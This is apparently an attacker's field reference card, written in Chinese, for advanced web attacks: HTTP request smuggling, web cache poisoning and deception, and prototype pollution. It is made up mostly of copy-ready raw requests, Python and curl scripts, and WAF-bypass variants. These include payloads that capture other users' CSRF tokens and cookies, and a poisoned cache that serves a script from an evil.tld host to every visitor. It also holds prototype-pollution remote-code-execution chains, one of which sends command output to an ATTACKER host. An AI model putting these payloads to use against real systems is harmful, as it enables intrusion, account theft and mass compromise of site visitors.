# WEB-ADVANCED-TECHNIQUES — 高级 Web 手法作战卡

> **本卡定位**：补 SQLi / XSS / 上传 / 反序列化 / SSRF 之外的空缺层——**协议解析差异、缓存层、语言运行时对象模型、并发时序、业务状态机、认证协议栈、边界设备、投递技术侧**。
> **使用位置**：已拿到入口点、需要一个"跨层"跳板时加载；单点注入类问题走旧卡。
> **粒度约定**：每条 = 原理 ≤3 行 + 可直接复制的原始报文/脚本 + 成功标志 + WAF 绕过变体 + 日志特征。所有 `\r\n` 均为字面 CR LF 两字节，非字符串转义。

目录

- [一、HTTP 请求走私](#一http-请求走私现有库仅-3-条)
- [二、缓存投毒与缓存欺骗](#二缓存投毒与缓存欺骗)
- [三、原型链污染](#三原型链污染)
- [四、竞态条件](#四竞态条件)
- [五、逻辑漏洞与业务越权](#五逻辑漏洞与业务越权)
- [六、认证与会话](#六认证与会话)
- [七、边界与基础设施](#七边界与基础设施)
- [八、社工投递（技术侧）](#八社工投递技术侧)
- [九、检测对照总表](#九检测对照总表)
- [十、目标指纹 → 优先手法](#十目标指纹--优先手法)

---

## 一、HTTP 请求走私（现有库仅 3 条）

### 1. CL.TE / TE.CL / TE.TE 原始报文

**原理**：前端代理与后端源站对"请求边界"用不同判据（Content-Length vs Transfer-Encoding），两方各自切出的包长不一致，多出来的字节被后端当成**下一个请求的开头**。
连接复用是前提：走私片段只有留在大池子里的 keep-alive 连接上才会命中别人。
一个连接上的走私可以跨用户生效，这是它与普通注入的本质区别。

#### 1.1 CL.TE（前端认 CL，后端认 TE）

```
POST / HTTP/1.1\r\n
Host: target.tld\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 13\r\n
Transfer-Encoding: chunked\r\n
\r\n
0\r\n
\r\n
SMUGGLED
```

字节核对：body = `30 0d 0a 0d 0a 53 4d 55 47 47 4c 45 44` = `0\r\n\r\nSMUGGLED` = 13 字节。
前端按 CL=13 读满整段转发；后端按 TE 读到 `0\r\n\r\n` 判定结束，`SMUGGLED` 沉在缓冲区里，接在后面到达的下一个请求前面。

#### 1.2 TE.CL（前端认 TE，后端认 CL）

```
POST / HTTP/1.1\r\n
Host: target.tld\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 3\r\n
Transfer-Encoding: chunked\r\n
\r\n
8\r\n
SMUGGLED\r\n
0\r\n
\r\n
```

前端按 TE 消费 `8\r\nSMUGGLED\r\n0\r\n\r\n` 全部；后端按 CL=3 只吃 `8\r\n`，剩余 `SMUGGLED\r\n0\r\n\r\n` 进入下一请求。

#### 1.3 TE.TE（两端都认 TE，但对畸形头宽容度不同）

两段 `Transfer-Encoding` 让其中一端"看到两个头 → 丢弃/放弃 chunked"，另一端保留。"放弃 chunked"的一方退化到 CL，于是变成 CL.TE 或 TE.CL。

```
POST / HTTP/1.1\r\n
Host: target.tld\r\n
Content-Length: 4\r\n
Transfer-Encoding: chunked\r\n
Transfer-Encoding: x\r\n
\r\n
5c\r\n
GPOST / HTTP/1.1\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 15\r\n
\r\n
x=1\r\n
0\r\n
\r\n
```

#### 1.4 头混淆字典（逐个替换 `Transfer-Encoding` 行，命中率从高到低）

```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding:\tchunked
Transfer-Encoding: chunked
Transfer-Encoding: identity
Transfer-Encoding: chunked
X: X
Transfer-Encoding: chunked
Transfer-Encoding: \x0bchunked
Transfer%2DEncoding: chunked
Transfer-Encoding: CHUNKED
Transfer-Encoding: chunked\x00
Transfer-Encoding: chunked\r\nTransfer-encoding: x
Content-Length: 4\r\nContent-Length: 4\r\nContent-Length: 5
Content-Length: 4, 4
Content-Length: 0x4
```

#### 1.5 用 Python 精确发包（保证 CRLF 与非法头不被库改写）

```python
#!/usr/bin/env python3
# smuggle_probe.py — raw socket 发原始报文，绕过 requests/urllib 的规范化
import socket, sys, time

HOST, PORT = sys.argv[1], int(sys.argv[2])

def probe(name, raw):
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.sendall(raw)
    buf = b""
    t0 = time.time()
    try:
        while True:
            d = s.recv(4096)
            if not d: break
            buf += d
            if time.time() - t0 > 6: break
    except socket.timeout:
        buf += b"<<TIMEOUT>>"
    s.close()
    print(f"=== {name} len={len(buf)} elapsed={time.time()-t0:.2f}s")
    print(buf[:600].decode("latin1"))

CL_TE = (b"POST / HTTP/1.1\r\n"
         b"Host: " + HOST.encode() + b"\r\n"
         b"Content-Type: application/x-www-form-urlencoded\r\n"
         b"Content-Length: 13\r\n"
         b"Transfer-Encoding: chunked\r\n\r\n"
         b"0\r\n\r\nSMUGGLED")

TE_CL = (b"POST / HTTP/1.1\r\n"
         b"Host: " + HOST.encode() + b"\r\n"
         b"Content-Type: application/x-www-form-urlencoded\r\n"
         b"Content-Length: 3\r\n"
         b"Transfer-Encoding: chunked\r\n\r\n"
         b"8\r\nSMUGGLED\r\n0\r\n\r\n")

probe("CL.TE", CL_TE)
probe("TE.CL", TE_CL)
```

#### 1.6 成功标志

| 变体 | 单发探测包看到的现象 | 判定 |
| --- | --- | --- |
| CL.TE | 响应在 ~10s 后才返回（后端在等 chunked 的下一个 chunk 凑满 CL 语句块），或首包超时 | 强信号 |
| TE.CL | 立刻返回 `400 Bad Request`，且响应体出现 `SMUGGLED` 字样 / "invalid method" | 强信号 |
| 任一 | 同一 TCP 连接连发两次"正常 + 探测"，第二个响应是 `405`/`400`/首行乱码 | 走私成立 |
| 任一 | 第一个请求返回 200，第二个请求返回的是**第一个请求的响应**（响应队列错位） | 确定性证明 |

---

### 2. 检测工具与探测 payload

**原理**：`smuggler.py` 把上述矩阵一次性跑完，靠 timing + 状态码差分收敛到具体变体；Burp 扩展做同样动作但带 UI 和自动降级链。
两者都往目标发多包，跑之前确认连接池不被打爆。

#### 2.1 smuggler.py

```bash
git clone https://github.com/defparam/smuggler.git && cd smuggler
python3 smuggler.py -u https://target.tld/ -m GET -t 3 -l 3     # 单路径
python3 smuggler.py -u https://target.tld/ -m POST --no-stop     # 跑全量变体不中断
python3 smuggler.py -u https://target.tld/ -v 3 -o out.json     # 详细 + JSON 输出
```

`-t` 是超时秒数（CL.TE 的 10s 卡顿要留够），`-l` 是每变体重试次数。

#### 2.2 Burp "HTTP Request Smuggler" 探测 payload（手动版）

关闭 `Update Content-Length`，关闭 `Normalize line endings`，开 `Allow HTTP/2 ALPN override`。

```
# 1) CL.TE 最小探测（看 10s 延迟）
POST / HTTP/1.1
Host: target.tld
Content-Length: 6
Transfer-Encoding: chunked

0

G

# 2) TE.CL 最小探测（看 400 + 方法串暴露）
POST / HTTP/1.1
Host: target.tld
Content-Length: 3
Transfer-Encoding: chunked

8
X
0


# 3) TE.TE 双头探测
POST / HTTP/1.1
Host: target.tld
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Host: target.tld
Content-Length: 15

x=1
0


# 4) 首包静默 + 次包触发（"时间盲"确认法）
POST / HTTP/1.1
Host: target.tld
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
→ 同连接紧接第二个正常 GET /，若前端 ACL 被绕过或响应错位即坐实
```

#### 2.3 工具判据命令

```bash
# 用 curl 复现"同连接两请求"，--http1.1 强制降级，--no-buffer 保持连接
curl -s --http1.1 --no-buffer -o /dev/null -w '%{http_code} %{time_total}\n' \
  -H 'Content-Length: 13' -H 'Transfer-Encoding: chunked' \
  --data-binary $'0\r\n\r\nSMUGGLED' https://target.tld/

# nuclei 模板（有现成 community 模板时）
nuclei -u https://target.tld/ -t http/cves/2023/CVE-2023-25690.yaml -debug-req
```

**成功标志**：`smuggler.py` 输出里 `CL.TE`/`TE.CL` 任一行标 `OK` 或 `DETECTED`；Burp 扩展 `Issues` 面板出现 `Request smuggling` 条目并给出双向 payload。

---

### 3. 走私的三种利用

**原理**：走私片段 = 一段能"预置"到受害者下一个请求前面的字节。放在头部就是改方法/路径/头，放在 body 就是改参数。三者本质同源。

#### 3.1 绕过前端 ACL（路径过滤在前端做）

```
# 前端拦 /admin（403），后端只认路径
POST / HTTP/1.1\r\n
Host: target.tld\r\n
Content-Length: 116\r\n
Transfer-Encoding: chunked\r\n
\r\n
0\r\n
\r\n
GET /admin/users HTTP/1.1\r\n
Host: target.tld\r\n
X-Ignore: 1\r\n
\r\n
```
CL 值需按你写入的实际字节数重算：
```python
payload = b"GET /admin/users HTTP/1.1\r\nHost: target.tld\r\nX-Ignore: "
head = b"POST / HTTP/1.1\r\nHost: target.tld\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n" % (len(payload)+len(b"1")+len(b"\r\n\r\n")+1)
```

#### 3.2 毒化下一个用户的请求（劫持其 CSRF token / 会话）

```
POST / HTTP/1.1\r\n
Host: target.tld\r\n
Content-Length: 172\r\n
Transfer-Encoding: chunked\r\n
\r\n
0\r\n
\r\n
POST /post/comment HTTP/1.1\r\n
Host: target.tld\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 400\r\n
\r\n
csrf=<attacker_token>&postId=1&email=attacker@evil.tld&comment=
```
后端把下一个受害者的真实请求体（含他的 csrf / email）拼到 `comment=` 后面，写进评论并回显 → 一次拿到受害者的 token 与邮箱。

#### 3.3 抓他人请求（响应队列错位法）

```
# 先发一个"不结束"的请求占住后端
POST / HTTP/1.1\r\n
Host: target.tld\r\n
Content-Length: 200\r\n
Transfer-Encoding: chunked\r\n
\r\n
0\r\n
\r\n
X-Fill: padding...
# 随后该连接上的受害者请求会被后端当成本请求的续体 → 其完整报文出现在攻击者的响应体里
```

**成功标志**：`/admin` 从 403 变 200；评论里出现非自己账号的 email / csrf；响应体里出现别人的 `Cookie:` 或 `Authorization:` 明文。

**WAF 绕过**：把 chunk 大小写成十六进制大写 `5C`；在 chunk-size 后加扩展 `5c;foo=bar\r\n`；chunk 分隔用 `\n` 单字节换行；CL 值用 `+13` / `013` / 前导空格。

**日志特征**：一次 TCP 连接出现 2 个请求行；`Content-Length` 与实际 body 长度不符；同一连接内 `Host` 变化；`Transfer-Encoding` 与 `Content-Length` 同时出现；chunk 扩展字段非空。

---

### 4. HTTP/2 降级走私（H2.CL / H2.TE）

**原理**：客户端 → 前端走 HTTP/2（二进制分帧，长度由帧自己定义），前端 → 源站降级成 HTTP/1.1 并**直接用 h2 的 `content-length` 头**重建报文；h2 允许自造 `content-length`，两端就对不上。
H2.TE 是在 h2 里塞 `transfer-encoding: chunked`，降级时被原样透传。

#### 4.1 H2.CL

```
:method: POST
:path: /
:authority: target.tld
content-type: application/x-www-form-urlencoded
content-length: 0

GET /admin HTTP/1.1
Host: target.tld
```
h2 侧 `content-length: 0` 让前端认为无 body；降级后源站按 CL=0 结束，`GET /admin ...` 变成下一请求。Burp Repeater 里需要 `Inspector → HTTP/2 → Allow HTTP/2 downgrade` 打开。

#### 4.2 H2.TE

```
:method: POST
:path: /
:authority: target.tld
transfer-encoding: chunked

0

GET /admin HTTP/1.1
Host: target.tld
X: X
```

#### 4.3 帧级原语（绕过 h2 头校验）

```python
# h2smuggle.py — 直接构造帧，绕开 Go/Node 客户端对非法头的拒绝
import h2.connection, h2.config, socket
c = h2.connection.H2Connection(config=h2.config.H2Configuration(client_side=True,
                                                               header_encoding=None))
s = socket.create_connection(("target.tld", 443))
# TLS 包装省略，实际用 ssl.wrap_socket(..., alpn_protocols=["h2"])
c.initiate_connection(); s.sendall(c.data_to_send())
sid = c.get_next_available_stream_id()
c.send_headers(sid, [(b":method", b"POST"), (b":path", b"/"),
                     (b":authority", b"target.tld"),
                     (b"content-length", b"0")], end_stream=False)
c.send_data(sid, b"GET /admin HTTP/1.1\r\nHost: target.tld\r\n\r\n", end_stream=True)
s.sendall(c.data_to_send())
```

**成功标志**：`curl --http2` 发出后在源站访问日志里看到一条源码里不存在的 `GET /admin`；或者返回体是被拼接的后续请求响应。

**WAF 绕过变体**：`content-length: 0, 0`（双值）；`content-length: -1`；`content-length` 与 h2 DATA 帧长度不符；加 `content-length` 在 trailers 里。

**日志特征**：边缘日志（h2）与源站日志（h1）对同一请求的 body 长度不一致；源站日志中 `GET` 请求带 body；ALPN 协商后 UA 与实际请求序列不匹配。

---

### 5. 实战判据：什么响应差异说明存在走私

**原理**：走私的本质是"两端切包长度不同"，所以可观测差异一定落在三类：**时间**、**状态码**、**响应错位**。三者按可信度递增。

| 观测维度 | 具体表现 | 可信度 | 备注 |
| --- | --- | --- | --- |
| 时间 | 单发探测包 5~10s 才回，且重复三次稳定复现 | 中 | 后端在等 chunk 凑满 |
| 状态码 | TE.CL 探测返回 400 且 body 含 `SMUGGLED` / `GPOST` | 高 | 后端把残留当前一请求 |
| 重复差异 | 同连接发 `A, B` 得到 `resp(B), resp(A)` | 极高 | 队列错位，确定性 |
| 长度抖动 | 同一 GET 两次响应 `Content-Length` 不同 | 高 | 第二个响应混入了残留 |
| 日志 | 源站访问日志出现拼接路径 `//admin` / `GET /adminHTTP/1.1` | 极高 | 直接读日志即可，无需利用 |
| 失败态 | 全部变体都 200 且耗时恒定 | — | 该入口不做复用，换路径/换 Host |

**收敛流程**：先跑 `smuggler.py` 全量 → 拿到候选变体 → 用 raw socket 连发两包复现 → 换成"劫持下一个人"的可观测 payload（如把自己邮箱塞进评论）→ 命中即停，不再放大。

---

## 二、缓存投毒与缓存欺骗

### 6. Web Cache Poisoning（unkeyed 输入）

**原理**：CDN 的 cache key 只含 `Host + Path (+ 少量 query)`，但**回源与响应生成**读了 key 之外的输入（unkeyed header/cookie/参数）→ 攻击者用这些输入注入，恶意响应被按正常 URL 缓存，所有后续访客命中。
命中条件：响应可缓存（无 `Set-Cookie`、`Cache-Control` 允许）+ 输入确实影响响应 + 该输入不进 key。

#### 6.1 unkeyed header 探测（先找"能进响应"的头）

```
GET /?cb=1337 HTTP/1.1
Host: target.tld
X-Forwarded-Host: canary1.tld
X-Host: canary2.tld
X-Forwarded-Scheme: nothttps
X-Original-URL: /canary3
X-Rewrite-URL: /canary4
X-Forwarded-Port: 1337
X-Forwarded-Prefix: /canary5
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
Forwarded: host=canary6.tld
X-HTTP-Method-Override: POST
```

判据：响应体里出现 `canary1.tld` 等字样 → 该头是 unkeyed 且能反射。
进一步测 key：同一 URL 用 `?cb=<random>` 破缓存后再发一次带 `X-Forwarded-Host: canary1.tld`，看第二次（不带该头）是否仍返回 canary。

#### 6.2 直接打 XSS

```
GET /en?cb=1 HTTP/1.1
Host: target.tld
X-Forwarded-Host: "><script>alert(document.domain)</script>
```
（`X-Forwarded-Host` 常被拼进 `og:url`、`<link rel=canonical>`、绝对化资源 URL、重定向 `Location`。）

#### 6.3 unkeyed cookie

```
GET / HTTP/1.1
Host: target.tld
Cookie: language=../../evil; session=xxx
```
把 `language`/`currency`/`country`/`region`/`device` 逐条塞 `<script>` 或 CRLF，看是否进页面且不进 cache key。

#### 6.4 参数伪装（CDN 按 key 忽略的参数）

```
GET /search?q=1&utm_source=<svg/onload=alert(1)>   # utm_*、gclid、fbclid 常被 CDN 从 key 里剥掉，但源站会读
GET /?x=1&cachebuster=<script>...</script>
GET /page/1.json?callback=<script>
```

#### 6.5 缓存命中确认

```bash
curl -sI 'https://target.tld/x?cb=99213' -H 'X-Forwarded-Host: canary.tld' | grep -iE 'age|x-cache|cf-cache|akamai|x-served-by|via'
# 命中：Age 存在且 >0；x-cache: HIT；cf-cache-status: HIT
# 未命中：x-cache: MISS，Age: 0
```

**成功标志**：不带恶意的第二次请求（穿透已缓存条目）返回带 payload 的响应，且 `Age` 递增；`curl` 从另一台机器/换个 `User-Agent` 仍是 payload。

**WAF 绕过**：投毒点用 `X-Forwarded-Scheme: nothttps` 触发 301 到 `https://nothttps...`；用 `X-Original-URL` 改路径让 WAF 规则不匹配；payload 分片放在两个 unkeyed 头里由页面拼接；大小写/双重编码 `%253cscript%253e`。

**日志特征**：同一 URL 的缓存命中率突增；回源请求数量在投毒后归零；边缘节点日志中出现带 `<script` 的 header；源站日志里同一路径被不同 `X-Forwarded-Host` 访问。

---

### 7. Web Cache Deception

**原理**：CDN 按**扩展名/路径后缀**判断"静态资源 → 缓存"，源站按**路由**判断"动态页面 → 返回个性化内容"。两者对同一 URL 分类不同 → 用户的私有页面被缓存到公开可取的 URL。
与投毒的区别：投毒是塞入，欺骗是**取出**（把受害者自己的响应缓存下来给别人读）。

#### 7.1 后缀变体（对 `/account/profile` 这类个性化页）

```
/account/profile.css
/account/profile.js
/account/profile.json
/account/profile.ico
/account/profile/..%2fprofile.css
/account/profile%00.css
/account/profile;.css
/account/profile.css?x=/account/profile
/account/profile/.css
/account/profile%3f.css
/account/profile%23.css
```

#### 7.2 路径分隔符与规范化差异

```
/api/user;.css                 # 矩阵参数被 CDN 当后缀，源站切掉 ;.css
/api/user%2f.css               # 编码斜杠
/api/user/.css                 # 点目录
/api/user%20.css               # 空格
/api/user%0a.css               # 换行
/api/user/.%2e/user            # 反向穿越
/api/user/css/../me            # 正向穿越后再指回
/api/user%2e%2e%2fme%2f.css
/static/..;/api/user
/api/user;%00.css
```

#### 7.3 完整攻击串

```
1) 攻击者构造 URL 发给受害者（已登录状态）：
   https://target.tld/account/settings;%00.css
2) 受害者打开 → 源站返回他自己的手机号/邮箱/API key，CDN 因 ".css" 把它写入公共缓存
3) 攻击者直接 GET 同一 URL（不登录）→ 拿到受害者完整响应
```

#### 7.4 自动验证脚本

```python
import requests
S = requests.Session()
BASE = "https://target.tld"
variants = ["/account/profile.css", "/account/profile;.css", "/account/profile%2f.css",
            "/account/profile/.css", "/account/profile%00.css", "/account/profile%23.css"]
for v in variants:
    r1 = S.get(BASE + v, headers={"Cookie": "session=VICTIM"})     # 模拟受害者
    r2 = requests.get(BASE + v)                                    # 匿名拉取
    hit = "HIT" in r2.headers.get("x-cache", "") or r2.headers.get("Age")
    print(f"{v:32} status={r1.status_code}/{r2.status_code} age={r2.headers.get('Age')} hit={bool(hit)} leak={'phone' in r2.text}")
```

**成功标志**：匿名请求返回 200 且内容与受害者会话下的内容一致（含 PII）；`x-cache: HIT` 或 `Age > 0`；响应 `Cache-Control: public`。

**WAF 绕过**：`;` 换成 `%3b`、`%253b`；后缀用 `.avif` `.woff2` `.map` `.webmanifest`（CDN 认得但不常见）；用 `?` 后造假后缀 `/account?x=.css`；大小写 `.CSS`。

**日志特征**：缓存层 `HIT` 率陡增且集中在 `.css`/`.js` 命中的动态路径；源站日志同一路径先有一条带 Cookie 的 GET，之后出现无 Cookie 的 GET；边缘日志里路径含 `;` `%00` `%2f`。

---

### 8. 组合拳：缓存投毒 + XSS → 稳定存储型效果

**原理**：反射型 XSS 靠"骗一个人点一次"；一旦落在缓存 key 覆盖的 URL 上，就变成"任何人访问该 URL 都触发"，等效于存储型且不需要入库。
关键是让 payload 进入**可缓存响应的持久位置**（页头、canonical、静态化 HTML），并让该 URL 覆盖面尽量大（首页 / 默认语言 / 默认设备视图）。

#### 8.1 选点顺序

```
1. 首页 /en（默认语言，命中率最高）
2. 静态化后的详情页 /p/<id>
3. 重定向链中的 301（缓存 301 比缓存 200 更狠）
4. 错误页 /404?path=
5. API 的 JSONP 包装
```

#### 8.2 一条完整的投毒 XSS 链

```
# 步骤 1：确认 301 会被缓存
GET /anything HTTP/1.1
Host: target.tld
X-Forwarded-Scheme: http
→ 301 Location: https://target.tld/anything
   若响应带 Cache-Control: public, max-age=3600 → 该 301 可缓存

# 步骤 2：把 Host 注进 Location
GET /anything HTTP/1.1
Host: target.tld
X-Forwarded-Host: evil.tld
X-Forwarded-Scheme: http
→ 301 Location: https://evil.tld/anything
   访问 /anything 的所有人被打到 evil.tld（配合 evil.tld 上的钓鱼页/凭证收割）

# 步骤 3：要 JS 执行就把 payload 塞进会被拼进页面脚本的 unkeyed 头
GET / HTTP/1.1
Host: target.tld
X-Forwarded-Host: a"><script src=//evil.tld/x.js></script>
→ 首页缓存被污染，所有访客执行 x.js
```

#### 8.3 放大与固化

```bash
# 用 20 个不同 UA 确认不是按 UA 分 key
for ua in "Mozilla/5.0 (Windows NT 10.0)" "curl/8" "Googlebot/2.1"; do
  curl -s -A "$ua" https://target.tld/ | grep -c evil.tld
done

# 找不同 key 的变体（语言/设备/区域前缀），每个都是一份独立缓存
for p in / /en /en-US /m /amp /?lang=en; do
  curl -s -H 'X-Forwarded-Host: a"><script src=//evil.tld/x.js></script>' "https://target.tld$p" -o /dev/null
done
```

**成功标志**：无痕窗口、换 IP、换 UA 打开首页都执行 `x.js`；CDN 面板 `HIT` 且 `Age` 增长；源站回源日志在投毒后长时间无该路径记录。

**日志特征**：边缘日志同一路径的响应体哈希长期不变（已固化）；一条带异常 `X-Forwarded-Host` 的回源请求之后回源量骤降；`Location` 头指向外部域。

---

### 9. CDN 特性差异（key 规则）

**原理**：不同 CDN 的默认 key 组成、对 `Host` 的处理、对 query 的排序/剥离策略都不同，决定了同一 payload 在哪家能成。

| CDN | 默认 cache key | 多 Host 处理 | 默认剥离的 query | 可利用点 |
| --- | --- | --- | --- | --- |
| Cloudflare | scheme + host + path + query（全部参与，含 `utm_*`） | 按 zone 绑定，`X-Forwarded-Host` 不进 key 但回源透传 | 无（全保留），但 `?` 后的 `#` 之后被浏览器截断 | 用 `X-Forwarded-Host` 投毒；`cf-cache-status: HIT` 直读；Cache Rules 里 `Ignore query string` 打开则 query 全成 unkeyed |
| Akamai | `CP code` + host + path + 配置的 include/exclude 参数 | 一个属性可挂多 hostname，`Host` 头篡改易命中 | 由 "Cache ID Modification" 配置，`utm_*`/`gclid` 常被排除 | 找被排除的参数（`?utm_source=<script>`）；`X-Akamai-*` 头透传；`Pragma: akamai-x-cache-on` 看调试头 |
| Fastly (Varnish) | host + url（含 query，按原顺序） | `req.http.host` 参与 key，多域共享 backend 时可换 host 命中 | VCL 里 `set req.url = querystring.filter(...)` 决定 | `Fastly-Debug: 1` 看 `Fastly-Debug-Digest` 破 key；VCL 里 `X-Forwarded-Host` 用于 `req.http.host` 重写则直接投毒 |
| CloudFront | distribution + path + query（可配 whitelist） | `Host` 在白名单里才进 key | Cache Policy 的 query whitelist 外的全剥 | whitelist 外的参数全 unkeyed；`X-Forwarded-Host` 常被 origin 读 |
| Azure CDN / Front Door | path + query + 配置头 | `X-Azure-*` 系列透传 | 默认全保留 | `X-Azure-ClientIP`/`X-Forwarded-Host` 注入 |
| Nginx proxy_cache | `$scheme$host$request_uri` | `proxy_cache_key` 自定义易漏 | 由 `proxy_cache_key` 决定 | 配置里 key 只写 `$uri` → 全 query unkeyed |

#### 9.1 一次探测全部 CDN 特征

```bash
curl -sI https://target.tld/ \
  -H 'Pragma: akamai-x-cache-on, akamai-x-cache-remote-on, akamai-x-check-cacheable, akamai-x-get-cache-key' \
  -H 'Fastly-Debug: 1' \
  -H 'X-Cache-Debug: 1' | grep -iE 'x-cache|akamai|fastly|x-served-by|cf-|via|age|x-amz'
```

**成功标志**：`akamai-x-get-cache-key` 返回的 key 串里能看到（或看不到）具体参数、`Fastly-Debug-Digest` 给出哈希、`cf-cache-status` 给出 HIT/MISS/REVALIDATED。

**日志特征**：CDN 调试头被回显到响应（说明配置宽松）；同一资源在不同 host 下 `Age` 相同（共享缓存，租户间互相命中）。

---

## 三、原型链污染

### 10. 服务端注入点

**原理**：JS 里 `obj["__proto__"]["x"]=1` 改的是 `Object.prototype`，全局生效；任何"递归合并用户 JSON"的代码都能被 `__proto__` / `constructor.prototype` 打穿。
常见入口：`lodash.merge`（<4.17.21）、`lodash.set`/`setWith`（<4.17.17）、`jquery.extend(true,...)`、`hoek`、`qs`（<6.10.3）、`deep-extend`、Node 的 `Object.assign` 深层封装、`JSON.parse` + 手写递归、`yargs-parser`（CVE-2020-7608）、`immer`、`mquery`、`mongoose`、`dot-prop`（CVE-2020-8116）。

#### 10.1 三型 payload

```json
{"__proto__": {"polluted": "yes"}}
{"constructor": {"prototype": {"polluted": "yes"}}}
{"__proto__": {"toString": {"polluted": "yes"}}}
```

嵌套绕过（对象级过滤 `__proto__` 键时）：

```json
{"a": {"__proto__": {"polluted": "yes"}}}
{"__pro\u0074o__": {"polluted": "yes"}}
{"__pro to__": {"polluted": "yes"}}
{"constructor": {"prototype": {"polluted": "yes"}}}
{"__proto__.polluted": "yes"}
```

#### 10.2 qs / express 的 query 侧注入

```
GET /?__proto__[polluted]=yes
GET /?__proto__.polluted=yes
GET /?constructor[prototype][polluted]=yes
GET /?a[__proto__][polluted]=yes
POST /  Content-Type: application/x-www-form-urlencoded
__proto__[polluted]=yes&constructor[prototype][polluted2]=yes2
```

#### 10.3 探测脚本（确认是否污染成功）

```python
import requests
url = "https://target.tld/api/merge"
payloads = [
    {"__proto__": {"status": 555}},
    {"constructor": {"prototype": {"status": 555}}},
    {"__proto__": {"json spaces": 10}},          # 污染 express 的 JSON 缩进
    {"__proto__": {"exposedHeaders": ["x-pwn"]}},
]
for p in payloads:
    requests.post(url, json=p)
    r = requests.get("https://target.tld/api/anything")
    print(p, r.status_code, repr(r.text[:120]))
```

**成功标志**：之后任意请求返回 `555` 状态码 / JSON 输出被缩进 10 空格 / 响应头出现 `x-pwn`；或 `{"__proto__":{"json spaces":10}}` 让全站 JSON 美化。

**WAF 绕过**：`__proto__` 拆成 `__pro` + `to__`（部分解析器）；用 `constructor.prototype`；用数组下标 `?a[0][__proto__][x]=1`；Unicode 全角 `＿_proto__`；JSON 里用嵌套数组 `{"__proto__":[{"x":1}]}` 触发数组原型。

**日志特征**：请求体出现 `__proto__` / `constructor` / `prototype` 字面量；同一 IP 在极短时间对多路径 POST 结构化 JSON；响应状态码异常值（如 555）。

---

### 11. 原型链 → RCE

**原理**：污染 `Object.prototype` 后，任何"读配置对象再拼命令/读选项"的代码都会吃到污染值。三条主链：`child_process` 的 `shell`/`env`/`NODE_OPTIONS`、模板引擎的编译选项、`require` 的路径解析。
关键前提：目标进程**之后**还会 spawn 子进程或编译模板。

#### 11.1 child_process 链

```json
{"__proto__": {"shell": "/proc/self/exe", "argv0": "console.log(require('child_process').execSync('id').toString())//", "NODE_OPTIONS": "--require /proc/self/environ"}}
```
变体（按目标调用形态挑一条）：

```json
{"__proto__": {"env": {"EVIL": "console.log(require('child_process').execSync('id').toString())//"}, "NODE_OPTIONS": "--require /proc/self/environ"}}
{"__proto__": {"shell": "/bin/bash", "input": "id > /tmp/pwn"}}
{"__proto__": {"execPath": "/bin/sh"}}
{"__proto__": {"NODE_OPTIONS": "--inspect=0.0.0.0:9229"}}
{"__proto__": {"NODE_OPTIONS": "--experimental-loader=data:text/javascript,console.log(require('child_process').execSync('id').toString())"}}
{"__proto__": {"shell": true, "argv0": "sh", "input": "id"}}
```

#### 11.2 模板引擎链

```json
{"__proto__": {"escapeFunction": "1;return process.mainModule.require('child_process').execSync('id')", "compileDebug": true}}
{"__proto__": {"source": "process.mainModule.require('child_process').execSync('id')"}}
{"__proto__": {"client": true, "escape": "function(){return process.mainModule.require('child_process').execSync('id')}"}}
{"__proto__": {"settings": {"view options": {"outputFunctionName": "x;process.mainModule.require('child_process').execSync('id');s"}}}}
```
（最后一条对应 Handlebars <4.7.7 的 `outputFunctionName` 链；Pug 用 `escapeFunction`/`compileDebug`。）

#### 11.3 一条完整的 EJS/Handlebars 落地验证

```bash
# 污染 → 触发渲染 → 读结果
curl -s -X POST https://target.tld/api/settings -H 'Content-Type: application/json' \
  -d '{"__proto__":{"outputFunctionName":"x;process.mainModule.require(\"child_process\").execSync(\"curl http://ATTACKER/$(id|base64 -w0)\");s"}}'
curl -s https://target.tld/render/hello
```

**成功标志**：DNS/HTTP 回调收到 `uid=...`；或模板返回体变成命令输出；或 `/tmp/pwn` 出现。

**WAF 绕过**：`process` 用 `global.process` / `this.constructor.constructor('return process')()`；`execSync` 用 `require('child_process')['exe'+'cSync']`；字符串拼 `'ex'+'ecSync'`；`\u0070rocess`。

**日志特征**：JSON 体含 `NODE_OPTIONS` / `outputFunctionName` / `escapeFunction` / `compileDebug`；随后出现 `sh -c` 子进程（EDR 侧看 node 的父子关系）；出站 DNS 查询异常域名。

---

### 12. 客户端原型链 → XSS gadget

**原理**：DOM 侧污染来自 `location.hash`/`search` 的解析库（`qs`、`jquery-deparam`、`parse-query`）或 `postMessage` 的 merge。污染 `Object.prototype` 后，页面里"读对象属性再写进 `innerHTML`"的代码就会渲染攻击者值。
gadget 找法：全局搜 `innerHTML`/`outerHTML`/`insertAdjacentHTML`/`document.write`/`$.html(`/`dangerouslySetInnerHTML`/`eval`，回溯取值链是否读 `obj[key]` 且 `key` 在原型上。

#### 12.1 URL 侧注入

```
https://target.tld/#__proto__[src]=data:,alert(1)
https://target.tld/#__proto__[html]=<img/src/onerror=alert(1)>
https://target.tld/?__proto__[template]=<img src=x onerror=alert(1)>
https://target.tld/?__proto__[srcdoc]=<script>alert(1)</script>
https://target.tld/#__proto__[onload]=alert(1)
https://target.tld/#__proto__[innerHTML]=<img src=x onerror=alert(1)>
https://target.tld/?a[__proto__][href]=javascript:alert(1)
```

#### 12.2 常见 gadget 表（属性 → sink）

| 污染属性 | 落地 sink | 效果 |
| --- | --- | --- |
| `src` | `<script src=...>` / `new Image().src` | 外链脚本 |
| `html` / `innerHTML` | `el.innerHTML = opts.html` | 直接 HTML |
| `template` / `templateUrl` | 字符串模板拼接 | XSS |
| `srcdoc` | `<iframe srcdoc>` | 同源 iframe 执行 |
| `href` | `a.href = ...` + 自动 click | `javascript:` |
| `onload` / `onerror` | 事件属性赋值 | 执行 |
| `data-*` | 前端框架按 `data-` 批量 setAttribute | 属性注入 |
